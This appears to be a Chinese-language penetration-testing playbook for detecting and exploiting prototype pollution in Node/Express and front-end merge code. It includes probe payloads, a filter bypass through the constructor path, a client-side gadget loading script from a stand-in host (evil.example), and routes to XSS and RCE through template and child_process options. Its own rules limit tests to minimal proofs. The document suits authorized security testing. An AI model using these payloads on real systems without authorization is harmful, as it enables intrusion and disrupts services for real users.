> 来源: RECONSTRUCTED（按类型层模块与上游语义重构）

# 原型污染打法

流：客户端/服务端分流探测 → 全局副作用确认 → gadget 链（XSS/RCE）到利用。难点在「污染成立」与「有 gadget 可用」是两步，别混。

## 适用信封

- 目标是 Node/Express 系（响应头/报错形态/框架指纹），或有明显前端深度合并行为（URL fragment 进路由、配置对象合并）。
- 输入能变成嵌套对象：JSON body、query 深解析（qs 类）、fragment 参数。
- JS 依赖里见 lodash.merge / deep-extend / hoek 一类 → 优先级上调。
- 站内有「用户设置/主题配置」类对象合并功能 → merge 点候选。

## 执行步骤

1. **分流**：输入反映进 DOM/前端路由 → 客户端线（步骤 2a）；进 API body/query → 服务端线（步骤 2b）。
2. **首轮探针**：
   - 2a 客户端：`#__proto__[polluted]=1`、`#constructor[prototype][polluted]=1` 进 fragment；开新页在控制台验 `Object.prototype.polluted` 是否留存。判据：留存 → 客户端污染成立。
   - 2b 服务端：`{"__proto__":{"polluted":true}}` 与 `{"constructor":{"prototype":{"polluted":true}}}` 双路径（过滤只封 `__proto__` 时第二条是命门）。判据看**后续干净请求的全局副作用**：
     - `{"__proto__":{"status":510}}` → 后续响应异常状态码；
     - `{"__proto__":{"json spaces":"  "}}` → JSON 序列化多出空格；
     - `{"__proto__":{"exposedHeaders":["x-pp-test"]}}` → 响应头多出测试头；
     - `{"__proto__":{"allowDots":true}}` / `parameterLimit` → 解析行为突变。
     先发污染包，再发一个干净包观察；连接池/worker 生命周期会影响可见性，重复一组确认。
3. **污染成立后找 gadget**（利用段，从输出反推）：
   - 客户端：路由/组件读 `config.role`、`options.src` 一类属性 → 污染 `__proto__[role]=admin` / `[src]=//evil.example/x.js` 到 XSS 或权限 UI 解锁；
   - 服务端：模板引擎选项污染（escapeFunction 类）→ RCE 候选；child_process 选项（env/NODE_OPTIONS/shell）在后续 spawn 时生效 → RCE 候选。
   判据：污染前后的同请求输出差异 + 攻击值真实生效（弹窗/角色变化/命令标记）→ 利用闭环。
4. **最小证明**：gadget 到 RCE 时命令只 `id`/`echo 唯一标记`；到 XSS 时只 `alert(document.domain)` 级证明，不挂外链窃取。
5. **留证**：污染包、干净观察包、gadget 生效包三段进 evidence。
6. **回灌**：确认的污染点（哪个接口/参数深合并）与生效 gadget 回灌短表；同站其它 merge 形态接口直接复用探针二连。

## 判成标准

- 污染 + gadget 双成立（XSS 生效 / 权限面变化 / 命令标记回传）→ 成洞，按最终利用形态定级。
- 仅污染成立（全局副作用在）但找不到 gadget → 记录「污染在位、无 gadget」，短表留档；30 分钟 gadget 搜索无果即收。
- 客户端只在无流量页面弹自己 → 低价值，按 cut 策略处理。

## 止损与红线

- 服务端探针一轮 ≤8 发；副作用观察用干净请求，不连环污染生产状态（全局污染会影响真实用户，验证后尽快失效——worker 重启自然清除，不主动重启服务）。
- 禁污染 `__proto__[status]` 之类造成持续 5xx 影响用户；验证即收。
- RCE gadget 命令 `id` 级封顶；不读生产密钥目录之外的东西。
- 客户端线验证注意浏览器插件/DevTools 干扰，用无痕窗口复测。
- 污染态残留检查：收队前发一次干净请求确认副作用消失（JSON 空格/头/status 全回基线）。
- gadget 搜索限于依赖清单可证范围，不凭空猜模板引擎。
- 污染验证避开整点/整分（定时任务常在整点跑 spawn 类逻辑，防误伤归因）。
- gadget 验证成功后同样做「干净请求回基线」确认，副作用残留即报告运维线索。
- 探针 payload 里的属性名用一次性随机串，防与业务真实字段撞名误判。

## 关联

- 知识库/prototype-pollution-test.md（探针表 / gadget 清单 / EJS·child_process 链 / 工具）
- 知识库/xss-test.md（XSS 收口口径）
- references/strategy/low-value-cut.md、rate-limit-and-ban-discipline.md
- rules/vuln-report-format.md、`rules/vuln-report-format.md` 证据链自查
- references/strategy/false-closure-prevention.md（污染在位无 gadget 的留档）
- 知识库/打穿短表.md（PP 行）、rules/hunt-iter.md（gadget 迭代）
- references/strategy/waf-evasion-strategy.md（`__proto__` 被拦换 constructor 路径）
- references/strategy/rescan_wave.md（依赖升级后回扫 gadget）
